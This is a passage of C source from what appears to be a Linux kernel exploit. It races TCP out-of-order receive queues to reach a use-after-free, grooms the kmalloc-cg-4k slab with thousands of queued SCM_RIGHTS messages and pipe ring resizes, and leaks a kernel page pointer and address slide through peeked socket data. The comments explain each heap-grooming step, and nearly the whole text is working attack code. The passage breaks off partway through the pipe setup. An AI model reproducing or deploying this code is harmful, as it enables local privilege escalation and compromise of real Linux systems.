static int full_scan_leak_payload(int descriptor, uint64_t *candidate)
{
	unsigned char data[OOO_LEN];
	uint64_t words[3] = { 0, 0, 0 };
	ssize_t received;

	memset(data, 0, sizeof(data));
	received = recv(descriptor, data, sizeof(data),
			MSG_PEEK | MSG_DONTWAIT);
	if (received < 0)
		return errno;
	if (received < (ssize_t)sizeof(words)) {
		fprintf(stderr, "LEAKSCAN short recv=%zd errno=%d\n", received, errno);
		return ENODATA;
	}
	memcpy(words, data, sizeof(words));
	leak_user_page_value = words[0];
	*candidate = words[2];
	fprintf(stderr, "LEAKSCAN recv=%zd w0=0x%llx w1=0x%llx w2=0x%llx\n",
		received, (unsigned long long)words[0],
		(unsigned long long)words[1],
		(unsigned long long)words[2]);
	if (g_prof.leak_use_vmsplice) {
		/* words[0] = struct page * of our vmsplice user page U;
		 * words[1] = pipe_buffer.offset | len<<32 (0 | 1<<32). */
		if (g_prof.struct_page_size == 0 ||
		    words[0] < g_prof.vmemmap_start ||
		    words[0] >= g_prof.vmemmap_end ||
		    ((words[0] - g_prof.vmemmap_start) %
		     g_prof.struct_page_size) != 0 ||
		    words[1] != (UINT64_C(1) << 32)) {
			fprintf(stderr, "LEAKSCAN invalid vmsplice page=%#llx offlen=%#llx\n",
				(unsigned long long)words[0],
				(unsigned long long)words[1]);
			return EFAULT;
		}
	}
	return 0;
}


static int full_establish_one_pair(struct full_socket_pair *pair,
				    int listener,
				    const struct sockaddr_in *address)
{
	int error_number;

	pair->tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (pair->tx < 0)
		return errno;
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	if (connect(pair->tx, (const struct sockaddr *)address,
		    sizeof(*address)) != 0)
		return errno;
	pair->rx = accept4(listener, NULL, NULL, SOCK_CLOEXEC);
	if (pair->rx < 0)
		return errno;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	return 0;
}

#define FULL_PAIR_THREADS 16U

struct full_pair_parallel_ctx {
	struct full_socket_pair *pairs;
	unsigned int count;
	atomic_uint next_index;
	atomic_int error;
	int cpus[FULL_PAIR_THREADS];
	int listeners[FULL_PAIR_THREADS];
	struct sockaddr_in addresses[FULL_PAIR_THREADS];
	unsigned int ncpu;
};

struct full_pair_parallel_arg {
	struct full_pair_parallel_ctx *ctx;
	unsigned int tid;
};

static void *full_pair_parallel_worker(void *opaque)
{
	struct full_pair_parallel_arg *arg = opaque;
	struct full_pair_parallel_ctx *ctx = arg->ctx;
	int cpu = ctx->cpus[arg->tid % ctx->ncpu];
	int listener = ctx->listeners[arg->tid];

	if (cpu >= 0) {
		cpu_set_t set;

		CPU_ZERO(&set);
		CPU_SET(cpu, &set);
		(void)sched_setaffinity(0, sizeof(set), &set);
	}
	for (;;) {
		unsigned int idx;
		int err;

		if (atomic_load_explicit(&ctx->error, memory_order_relaxed) != 0)
			break;
		idx = atomic_fetch_add_explicit(&ctx->next_index, 1U,
						memory_order_relaxed);
		if (idx >= ctx->count)
			break;
		/* Each worker owns its listener, so this worker's tx is
		 * always accepted by the same worker as its exact rx pair. */
		err = full_establish_one_pair(&ctx->pairs[idx], listener,
					      &ctx->addresses[arg->tid]);
		if (err != 0) {
			atomic_store_explicit(&ctx->error, err,
					      memory_order_relaxed);
			break;
		}
	}
	return NULL;
}

static int full_establish_pairs_parallel(struct full_socket_pair *pairs,
					 unsigned int count, int avoid_cpu)
{
	struct full_pair_parallel_ctx ctx;
	struct full_pair_parallel_arg args[FULL_PAIR_THREADS];
	pthread_t threads[FULL_PAIR_THREADS];
	unsigned int nthreads;
	unsigned int created = 0;
	unsigned int i;
	int one = 1;

	if (count == 0)
		return 0;
	memset(&ctx, 0, sizeof(ctx));
	ctx.pairs = pairs;
	ctx.count = count;
	atomic_init(&ctx.next_index, 0);
	atomic_init(&ctx.error, 0);
	ctx.ncpu = proc_allowed_cpus(ctx.cpus, FULL_PAIR_THREADS, avoid_cpu);
	if (ctx.ncpu == 0) {
		ctx.cpus[0] = -1;
		ctx.ncpu = 1;
	}
	nthreads = count < FULL_PAIR_THREADS ? count : FULL_PAIR_THREADS;
	for (i = 0; i < nthreads; i++)
		ctx.listeners[i] = -1;
	for (i = 0; i < nthreads; i++) {
		int fd;
		socklen_t alen;
		struct sockaddr_in local;

		fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
		if (fd < 0)
			goto listener_fail;
		if (set_integer_option(fd, SOL_SOCKET, SO_REUSEADDR, one) != 0)
			goto fd_fail;
		memset(&local, 0, sizeof(local));
		local.sin_family = AF_INET;
		local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
		if (bind(fd, (struct sockaddr *)&local, sizeof(local)) != 0 ||
		    listen(fd, 4096) != 0)
			goto fd_fail;
		alen = sizeof(ctx.addresses[i]);
		if (getsockname(fd, (struct sockaddr *)&ctx.addresses[i],
				&alen) != 0)
			goto fd_fail;
		ctx.listeners[i] = fd;
		continue;
fd_fail:
		{
			int e = errno ? errno : EIO;

			close(fd);
			for (unsigned int j = 0; j < i; j++) {
				if (ctx.listeners[j] >= 0)
					close(ctx.listeners[j]);
				ctx.listeners[j] = -1;
			}
			return e;
		}
	}
	for (i = 0; i < nthreads; i++) {
		args[i].ctx = &ctx;
		args[i].tid = i;
		threads[i] = 0;
		if (pthread_create(&threads[i], NULL,
				   full_pair_parallel_worker, &args[i]) == 0)
			created++;
		else
			threads[i] = 0;
	}
	if (created == 0) {
		args[0].ctx = &ctx;
		args[0].tid = 0;
		full_pair_parallel_worker(&args[0]);
	} else {
		for (i = 0; i < nthreads; i++)
			if (threads[i] != 0)
				(void)pthread_join(threads[i], NULL);
	}
	for (i = 0; i < nthreads; i++)
		if (ctx.listeners[i] >= 0)
			close(ctx.listeners[i]);
	return atomic_load_explicit(&ctx.error, memory_order_relaxed);

listener_fail:
	for (i = 0; i < nthreads; i++)
		if (ctx.listeners[i] >= 0)
			close(ctx.listeners[i]);
	return errno ? errno : EIO;
}

static int full_wait_guards_held(struct full_socket_pair *guards,
				 unsigned int first, unsigned int end)
{
	uint64_t settled[FULL_GUARD_BITMAP_WORDS];
	uint64_t deadline_ns = deadline_after_ms(5000U);
	unsigned int remaining = end - first;
	unsigned int i;

	memset(settled, 0, sizeof(settled));
	while (remaining != 0U) {
		for (i = first; i < end; i++) {
			struct tcp_info information;
			socklen_t size = sizeof(information);
			unsigned int bit = i - first;
			uint64_t mask = UINT64_C(1) << (bit & 63U);
			int queued = 0;

			if ((settled[bit >> 6] & mask) != 0U)
				continue;
			memset(&information, 0, sizeof(information));
			if (ioctl(guards[i].rx, FIONREAD, &queued) != 0)
				return errno;
			if (getsockopt(guards[i].tx, IPPROTO_TCP, TCP_INFO,
				       &information, &size) != 0)
				return errno;
			if (queued == 1 && information.tcpi_unacked == 0U) {
				settled[bit >> 6] |= mask;
				remaining--;
			}
		}
		if (remaining == 0U)
			break;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		sched_yield();
	}
	return 0;
}

static int full_arm_guards(struct full_socket_pair *guards,
			   unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = first; i < end; i++) {
		unsigned char byte = (unsigned char)i;

		error_number = send_once(guards[i].tx, &byte, sizeof(byte));
		if (error_number != 0)
			return error_number;
	}
	return full_wait_guards_held(guards, first, end);
}

static int full_drain_guard(struct full_socket_pair *pair)
{
	uint64_t deadline_ns = deadline_after_ms(2000U);
	unsigned char bytes[64];
	int drained = 0;

	for (;;) {
		ssize_t received = recv(pair->rx, bytes, sizeof(bytes),
					MSG_DONTWAIT);

		if (received > 0) {
			/* Drain every queued byte.  A retried qslot probe
			 * used to leave two bytes in the held guards, which
			 * made the next queued==1 wait spin until its 5 s
			 * timeout on every attempt. */
			drained += (int)received;
			continue;
		}
		if (received == 0)
			return drained > 0 ? 0 : ECONNRESET;
		if (errno == EINTR)
			continue;
		if (errno == EAGAIN || errno == EWOULDBLOCK) {
			if (drained > 0)
				return 0;
			if (interrupted != 0 || monotonic_ns() >= deadline_ns)
				return ETIMEDOUT;
			sched_yield();
			continue;
		}
		return errno;
	}
}

static int full_drain_guards(struct full_socket_pair *guards,
			     unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = first; i < end; i++) {
		error_number = full_drain_guard(&guards[i]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_drain_guards_reverse(struct full_socket_pair *guards,
				     unsigned int first,
				     unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = end; i > first; i--) {
		error_number = full_drain_guard(&guards[i - 1U]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_reclaim_reserved_guards(
	struct full_socket_pair *guards,
	const int reclaim_cpus[FULL_RECLAIM_CPU_COUNT])
{
	unsigned int i;
	int error_number;
	int sleep_result;

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int remote_first = end_guard -
			FULL_REMOTE_KICK_GUARDS_PER_CPU;
		unsigned int donor_index =
			(i + 1U) % FULL_RECLAIM_CPU_COUNT;

		error_number = pin_current_thread(reclaim_cpus[donor_index]);
		if (error_number != 0)
			return error_number;
		error_number = full_drain_guards_reverse(guards, remote_first,
							 end_guard);
		if (error_number != 0)
			return error_number;
	}
	do {
		sleep_result = usleep(FULL_DEFER_SETTLE_US);
	} while (sleep_result != 0 && errno == EINTR && !stopping());
	if (sleep_result != 0)
		return errno != 0 ? errno : EIO;

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_LOCAL_TAIL_GUARDS_PER_CPU;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			return error_number;
		error_number = full_drain_guards_reverse(guards, first_guard,
							 end_guard);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static void full_cleanup_safe_leak_gate_miss(struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	int thread_error;

	atomic_store_explicit(&stage->aux_argument.phase, -1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("safe leak-miss aux join failed", false);
	stage->aux_joined = true;
	if (stage->aux.tx >= 0) {
		(void)close(stage->aux.tx);
		stage->aux.tx = -1;
		closed++;
	}
	if (stage->aux.rx >= 0) {
		(void)close(stage->aux.rx);
		stage->aux.rx = -1;
		closed++;
	}
}

static void full_cleanup_safe_final_gate_miss(
	struct full_exploit_stage *stage,
	int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
	bool prime_only)
{
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = {
		q_cpu, v_cpu, morph_cpu, old_cpu
	};
	unsigned int guards_drained = 0;
	unsigned int guard_fds_closed = 0;
	unsigned int i;
	int error_number;

	if (stage->pre_armed) {
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-drain CPU migration failed",
				false);
		error_number = full_drain_guards(stage->guards, 0U,
						 FULL_FIRST_DRAIN_COUNT);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-guard drain failed", false);
		guards_drained += FULL_FIRST_DRAIN_COUNT;
		error_number = full_reclaim_reserved_guards(stage->guards,
							    reclaim_cpus);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss reserved-guard reclaim failed", false);
		guards_drained += FULL_RECLAIM_CPU_COUNT *
			FULL_RECLAIM_GUARDS_PER_CPU;
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss close CPU migration failed", false);
		if (stage->flush_armed) {
			error_number = full_drain_topup_guards();
			if (error_number != 0)
				distinct_quarantine(
					"final-miss topup-guard drain failed",
					false);
			stage->flush_armed = false;
		}
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0 &&
		    setsockopt(stage->guards[i].tx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard tx linger failed",
					    false);
		if (stage->guards[i].rx >= 0 &&
		    setsockopt(stage->guards[i].rx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard rx linger failed",
					    false);
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0) {
			(void)close(stage->guards[i].tx);
			stage->guards[i].tx = -1;
			guard_fds_closed++;
		}
		if (stage->guards[i].rx >= 0) {
			(void)close(stage->guards[i].rx);
			stage->guards[i].rx = -1;
			guard_fds_closed++;
		}
	}
	/* flush_guards belong to the persistent per-process pool; they were
	 * drained above and must stay open for later stages/attempts. */
	stage->flush_guards = NULL;
	stage->flush_made = 0;
	stage->flush_armed = false;
	free(stage->guards);
	stage->guards = NULL;
}

/* Drain kmalloc-cg-4k free objects before the leak pipe resize.
 *
 * kcalloc(64, 40) = 2560 B in pipe_resize_ring() uses GFP_KERNEL_ACCOUNT,
 * so the ring lands in kmalloc-cg-4k (8 objects per order-3 slab, same
 * 32 KiB order as the skb frag page), not in the unaccounted kmalloc-2k
 * cache.
 *
 * A queued AF_UNIX SCM_RIGHTS message keeps one struct scm_fp_list
 * alive; __scm_send() allocates it with GFP_KERNEL_ACCOUNT for 2064 B ->
 * kmalloc-cg-4k.  Queuing >=12288 such messages on q_cpu fills every
 * partial slab in that cache, so the following pipe-ring resize
 * allocations (order-3 slabs) must request fresh slabs from buddy and
 * reclaim the just-freed frag page on q_cpu's PCP list.
 */
#define FULL_LEAK_SCM_DRAIN_DEFAULT 12288U
#define FULL_LEAK_SCM_DRAIN_TOPUP   1024U
#define FULL_LEAK_SCM_DRAIN_MAX     32768U
#define FULL_LEAK_SCM_MAX_PAIRS     512U

struct full_scm_pool {
	int pairs[FULL_LEAK_SCM_MAX_PAIRS][2];
	unsigned int pair_count;
	unsigned int messages;
	int pass_fd;
	int last_error;
};

static struct full_scm_pool g_scm_pool = { .pass_fd = -1 };

static void full_scm_pool_release(void)
{
	unsigned int i;

	for (i = 0; i < g_scm_pool.pair_count; i++) {
		if (g_scm_pool.pairs[i][0] >= 0)
			(void)close(g_scm_pool.pairs[i][0]);
		if (g_scm_pool.pairs[i][1] >= 0)
			(void)close(g_scm_pool.pairs[i][1]);
		g_scm_pool.pairs[i][0] = -1;
		g_scm_pool.pairs[i][1] = -1;
	}
	g_scm_pool.pair_count = 0;
	g_scm_pool.messages = 0;
	g_scm_pool.last_error = 0;
	if (g_scm_pool.pass_fd >= 0) {
		(void)close(g_scm_pool.pass_fd);
		g_scm_pool.pass_fd = -1;
	}
}

static int full_scm_pool_ensure(unsigned int target)
{
	unsigned char payload = 'S';
	struct iovec iov = { .iov_base = &payload, .iov_len = 1 };
	char cbuf[CMSG_SPACE(sizeof(int))];
	int added = 0;

	if (target == 0)
		return 0;
	if (g_scm_pool.pass_fd < 0) {
		g_scm_pool.pass_fd = open("/dev/null", O_RDONLY | O_CLOEXEC);
		if (g_scm_pool.pass_fd < 0) {
			g_scm_pool.last_error = errno;
			return 0;
		}
	}
	while (g_scm_pool.messages < target && !stopping()) {
		unsigned int pair;
		int sv[2];
		int sockbuf = 4 * 1024 * 1024;

		if (g_scm_pool.pair_count >= FULL_LEAK_SCM_MAX_PAIRS) {
			g_scm_pool.last_error = EMFILE;
			break;
		}
		if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv) != 0) {
			g_scm_pool.last_error = errno;
			break;
		}
		(void)setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sockbuf,
				 sizeof(sockbuf));
		(void)setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &sockbuf,
				 sizeof(sockbuf));
		pair = g_scm_pool.pair_count++;
		g_scm_pool.pairs[pair][0] = sv[0];
		g_scm_pool.pairs[pair][1] = sv[1];
		for (;;) {
			struct msghdr msg;
			struct cmsghdr *cmsg;
			ssize_t sent;

			if (g_scm_pool.messages >= target)
				break;
			memset(&msg, 0, sizeof(msg));
			memset(cbuf, 0, sizeof(cbuf));
			msg.msg_iov = &iov;
			msg.msg_iovlen = 1;
			msg.msg_control = cbuf;
			msg.msg_controllen = sizeof(cbuf);
			cmsg = CMSG_FIRSTHDR(&msg);
			cmsg->cmsg_level = SOL_SOCKET;
			cmsg->cmsg_type = SCM_RIGHTS;
			cmsg->cmsg_len = CMSG_LEN(sizeof(int));
			memcpy(CMSG_DATA(cmsg), &g_scm_pool.pass_fd,
			       sizeof(int));
			sent = sendmsg(sv[0], &msg,
				       MSG_DONTWAIT | MSG_NOSIGNAL);
			if (sent == 1) {
				g_scm_pool.messages++;
				added++;
				continue;
			}
			if (sent < 0 && errno == EINTR)
				continue;
			if (sent < 0 && (errno == EAGAIN ||
					 errno == EWOULDBLOCK ||
					 errno == ENOBUFS))
				break;
			g_scm_pool.last_error = sent < 0 ? errno : EIO;
			return added;
		}
	}
	return added;
}

static int full_scm_drain_prepare(void)
{
	unsigned long base = FULL_LEAK_SCM_DRAIN_DEFAULT;
	unsigned long topup = FULL_LEAK_SCM_DRAIN_TOPUP;
	unsigned long target;
	const char *e;
	int added;

	e = getenv("LEAK_SCM_DRAIN");
	if (e != NULL && e[0] != '\0')
		base = strtoul(e, NULL, 0);
	e = getenv("LEAK_SCM_TOPUP");
	if (e != NULL && e[0] != '\0')
		topup = strtoul(e, NULL, 0);
	if (base == 0) {
		fprintf(stderr,
			"LEAK_SCM_DRAIN total=%u added=0 pairs=%u disabled=1\n",
			g_scm_pool.messages, g_scm_pool.pair_count);
		return 0;
	}
	if (g_scm_pool.messages == 0)
		target = base;
	else
		target = (unsigned long)g_scm_pool.messages + topup;
	if (target > FULL_LEAK_SCM_DRAIN_MAX)
		target = FULL_LEAK_SCM_DRAIN_MAX;
	added = full_scm_pool_ensure((unsigned int)target);
	fprintf(stderr,
		"LEAK_SCM_DRAIN total=%u added=%d pairs=%u errno=%d\n",
		g_scm_pool.messages, added, g_scm_pool.pair_count,
		g_scm_pool.last_error);
	if (g_scm_pool.messages < target)
		fprintf(stderr,
			"LEAK_SCM_DRAIN_SHORT target=%lu total=%u added=%d pairs=%u errno=%d\n",
			target, g_scm_pool.messages, added,
			g_scm_pool.pair_count, g_scm_pool.last_error);
	return added;
}

static bool full_run_leak_stage(struct full_leak_stage *stage,
				unsigned int stage_index,
				const struct distinct_config *base_config,
				const struct sock_filter *filter,
				int old_cpu, int morph_cpu, int v_cpu,
				int q_cpu,
				uint64_t *validated_slide)
{
	struct distinct_config config = *base_config;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	uint64_t candidate = 0;
	unsigned int aux_ooo = 0;
	unsigned int aux_rmem_before = 0, aux_blk_before = 0;
	unsigned int aux_rmem_after = 0, aux_blk_after = 0;
	unsigned int fd_budget;
	unsigned int unacked = UINT_MAX;
	unsigned int i;
	int queued = 0;
	int error_number;
	int thread_error;
	bool aux_before_ok;
	bool aux_after_ok;
	bool aux_skb_freed;

	full_init_leak_stage(stage);
	stage->aux_argument.cpu = q_cpu;
	stage->aux_argument.b_cpu = q_cpu;
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	{
		const char *le = getenv("LEAK_ATTEMPTS");
		const char *ge = getenv("GATE_ATTEMPTS");
		const char *ae = le ? le : ge;
		unsigned long gv;

		if (ae && (gv = strtoul(ae, NULL, 0)) >= 1 &&
		    gv <= DISTINCT_MAX_ATTEMPTS)
			config.attempts = (unsigned int)gv;
	}
	config.delay_us = full_leak_delay_us[stage_index];
	config.port_offset = full_stage_port_offset(false, stage_index);

	error_number = make_aux_pair(filter, &stage->aux);
	if (error_number != 0) {
		fprintf(stderr, "DBG make_aux_pair rc=%d errno=%d\n", error_number, errno);
		distinct_quarantine("leak aux pair allocation failed", false);
	}
	/* aux.rx ends up with the freed B skb linked in its receive queue
	 * after the leak; park duplicates in the keeper before any purge so
	 * a fatal signal can never close the last reference. */
	keeper_hold_fd(stage->aux.tx);
	keeper_hold_fd(stage->aux.rx);
	thread_error = pthread_create(&stage->aux_thread, NULL,
				      full_leak_aux_thread,
				      &stage->aux_argument);
	if (thread_error != 0)
		distinct_quarantine("leak aux thread allocation failed", false);
	stage->aux_started = true;
	if (!distinct_wait_nonzero(&stage->aux_argument.ready,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak aux L preparation failed", false);
	if (ioctl(stage->aux.rx, FIONREAD, &queued) != 0 || queued != 0)
		distinct_quarantine("leak aux L filter state ambiguous", false);
	if (decoy_enabled()) {
		if (decoy_reuse_acquire(&stage->decoys, filter,
					old_cpu, morph_cpu, v_cpu, q_cpu,
					"stage=A") == 0) {
			full_cleanup_safe_leak_gate_miss(stage);
			return false;
		}
	} else {
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine("leak reclaim CPU migration failed",
					    false);
	}
	if (full_prime_fclone_slab(q_cpu) < 0)
		fprintf(stderr, "PRIME_SLAB unavailable cpu=%d\n", q_cpu);

	/* Arm the window-hold decoys BEFORE the race: Q has no unacked data
	 * yet, so its retransmit timer cannot fire during the ~0.5 s D/L
	 * arm and corrupt the victim's stale OOO rbtree (rb_first/rb_next
	 * panic).  D/L fclone allocations are live on non-q_cpu CPUs before
	 * the race and never touch the future stale slot. */
	{
		bool decoy_armed = false;

		if (stage->decoys.count != 0) {
			unsigned int ds = decoy_arm_l(&stage->decoys, q_cpu);

			fprintf(stderr, "DECOY_ARM_L stage=A sent=%u\n", ds);
			if (ds != stage->decoys.count) {
				decoy_discard(&stage->decoys);
				full_cleanup_safe_leak_gate_miss(stage);
				return false;
			}
			decoy_armed = true;
		}
		error_number = distinct_run_dual_race(&config, filter, old_cpu,
						      morph_cpu, v_cpu, q_cpu,
						      &stage->race);
		if (error_number != 0) {
			if (decoy_armed)
				decoy_discard(&stage->decoys);
			else
				decoy_reuse_return(&stage->decoys);
			full_cleanup_safe_leak_gate_miss(stage);
			if (stopping())
				distinct_quarantine("deadline during leak gate",
						    false);
			return false;
		}
	}
	keeper_hold_fd(stage->race.old_fd);
	if (!stage->race.hazardous)
		distinct_quarantine("leak gate returned without hazardous root",
				    false);
	stage->gate = true;
	lab_leak_hazardous = 1;
	fprintf(stderr, "LEAKMARK root\n");
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	pin_check_effective(q_cpu, "root");
	if (stage->decoys.count != 0)
		stage->aux_argument.decoys = &stage->decoys;
	/* Decoys are already armed before the race; immediately send aux L
	 * and hand phase 2 to close q_fd + send aux B back-to-back. */
	atomic_store_explicit(&stage->aux_argument.phase, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	{
		uint64_t l_end = deadline_after_ms(BARRIER_TIMEOUT_MS);
		while (atomic_load_explicit(&stage->aux_argument.l_done,
					    memory_order_acquire) == 0) {
			if (stopping() || monotonic_ns() >= l_end)
				break;
			sched_yield();
		}
	}
	if (atomic_load_explicit(&stage->aux_argument.l_done,
				 memory_order_acquire) == 0 ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak aux L reclaim failed", false);
	fprintf(stderr, "LEAKMARK l_sent\n");
	/* Immediately hand phase 2 to the aux thread: close q_fd and send
	 * aux B on q_cpu without a scheduling point in between, so B remains
	 * within aux L's initial cwnd and its fclone allocation pops the
	 * just-freed stale slot. */
	stage->aux_argument.close_fd = stage->race.q_fd;
	atomic_store_explicit(&stage->aux_argument.phase, 2,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	{
		uint64_t b_end = deadline_after_ms(BARRIER_TIMEOUT_MS);
		while (atomic_load_explicit(&stage->aux_argument.b_done,
					    memory_order_acquire) == 0) {
			if (stopping() || monotonic_ns() >= b_end)
				break;
			sched_yield();
		}
	}
	if (atomic_load_explicit(&stage->aux_argument.b_done,
				 memory_order_acquire) == 0 ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0) {
		if (atomic_load_explicit(&stage->aux_argument.q_closed,
					 memory_order_acquire) == 0)
			distinct_quarantine("leak Q close failed", false);
		distinct_quarantine("leak B reclaim failed", false);
	}
	stage->race.q_fd = -1;
	fprintf(stderr, "LEAKMARK q_closed\n");
	fprintf(stderr, "LEAKMARK b_done\n");
	if (stage->decoys.count != 0) {
		unsigned int ds;
		int decoy_bad;

		ds = decoy_fire_b(&stage->decoys, q_cpu);
		fprintf(stderr,
			"DECOY_FIRE stage=A pairs=%u sent=%u ooo=%u err_pairs=%u incomplete=%d incomplete_n=%u\n",
			stage->decoys.count, ds, stage->decoys.ooo,
			stage->decoys.err_pairs,
			stage->decoys.incomplete ? 1 : 0,
			stage->decoys.incomplete_count);
		decoy_bad = stage->decoys.incomplete ||
			ds != stage->decoys.count ||
			stage->decoys.ooo < stage->decoys.count ||
			stage->decoys.err_pairs != 0U;
		stage->aux_argument.decoys = NULL;
		if (decoy_bad) {
			fprintf(stderr,
				"DECOY_INCOMPLETE stage=%u incomplete=%u; abandoning leak victim without purge\n",
				stage_index, stage->decoys.incomplete_count);
			atomic_store_explicit(&stage->aux_argument.release, 1,
					      memory_order_release);
			distinct_futex_wake(&stage->aux_argument.release);
			thread_error = pthread_join(stage->aux_thread, NULL);
			if (thread_error != 0)
				distinct_quarantine(
					"leak decoy-incomplete aux join failed",
					false);
			stage->aux_joined = true;
			stage->race.victim_fd = -1;
			decoy_park(&stage->decoys);
			return false;
		}
	}
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	pin_check_effective(q_cpu, "decoy_done");
	{
		unsigned int aooo = 0;
		unsigned int armem = 0, ablk = 0;
		int q1 = 0;
		(void)ioctl(stage->aux.rx, FIONREAD, &q1);
		(void)read_ooo_packets(stage->aux.rx, &aooo);
		aux_before_ok =
			read_socket_meminfo(stage->aux.rx, &armem, &ablk) == 0;
		aux_rmem_before = aux_before_ok ? armem : 0;
		aux_blk_before = aux_before_ok ? ablk : 0;
		fprintf(stderr, "LEAKAUX before_purge ooo=%u rmem=%u bl=%u fionread=%d\n",
			aooo, aux_rmem_before, aux_blk_before, q1);
	}
	{
		int vr = diag_prepurge(stage->race.victim_fd, 2, stage_index,
				       stage->race.attempt);

		if (vr == 0) {
			fprintf(stderr,
				"LEAK_VERIFY_MISS stage=%u attempt=%u; abandoning victim without purge\n",
				stage_index, stage->race.attempt);
			atomic_store_explicit(&stage->aux_argument.release, 1,
					      memory_order_release);
			distinct_futex_wake(&stage->aux_argument.release);
			thread_error = pthread_join(stage->aux_thread, NULL);
			if (thread_error != 0)
				distinct_quarantine(
					"leak verify-miss aux join failed",
					false);
			stage->aux_joined = true;
			stage->race.victim_fd = -1;
			decoy_park(&stage->decoys);
			return false;
		}
		if (vr < 0) {
			decoy_park(&stage->decoys);
			pause_retain("verify_error");
		}
		if (vr == 2) {
			fprintf(stderr,
				"LEAK_VERIFY_REQUIRED stage=%u attempt=%u; refusing unverified purge\n",
				stage_index, stage->race.attempt);
			decoy_park(&stage->decoys);
			pause_retain("verify_required");
		}
	}
	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("leak natural stale purge failed", false);
	fprintf(stderr, "LEAKMARK victim_purge\n");
	{
		unsigned int aooo = 0;
		unsigned int armem = 0, ablk = 0;
		(void)read_ooo_packets(stage->aux.rx, &aooo);
		aux_after_ok =
			read_socket_meminfo(stage->aux.rx, &armem, &ablk) == 0;
		aux_rmem_after = aux_after_ok ? armem : 0;
		aux_blk_after = aux_after_ok ? ablk : 0;
		fprintf(stderr, "LEAKAUX after_purge ooo=%u rmem=%u bl=%u\n",
			aooo, aux_rmem_after, aux_blk_after);
	}
	aux_skb_freed = aux_before_ok && aux_after_ok &&
		aux_rmem_before != 0U && aux_rmem_after == 0U;
	fprintf(stderr,
		"LEAKAUX_PURGE aux_freed=%d before_ok=%d after_ok=%d\n",
		aux_skb_freed ? 1 : 0, aux_before_ok ? 1 : 0,
		aux_after_ok ? 1 : 0);
	fd_budget = pipe_budget_from_rlimit();
	if (fd_budget < FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("leak pipe fd budget insufficient", false);
	stage->pipes = calloc(FULL_LEAK_PIPE_COUNT, sizeof(*stage->pipes));
	if (stage->pipes == NULL)
		distinct_quarantine("leak pipe descriptor allocation failed", false);
	for (i = 0; i < FULL_LEAK_PIPE_COUNT; i++) {
		stage->pipes[i][0] = -1;
		stage->pipes[i][1] = -1;
	}
	stage->pipes_made = create_pipes(stage->pipes,
					 FULL_LEAK_PIPE_COUNT);
	if (stage->pipes_made != FULL_LEAK_PIPE_COUNT) {
		unsigned int pi;

		for (pi = 0; pi < stage->pipes_made; pi++) {
			if (stage->pipes[pi][0] >= 0)
				(void)close(stage->pipes[pi][0]);
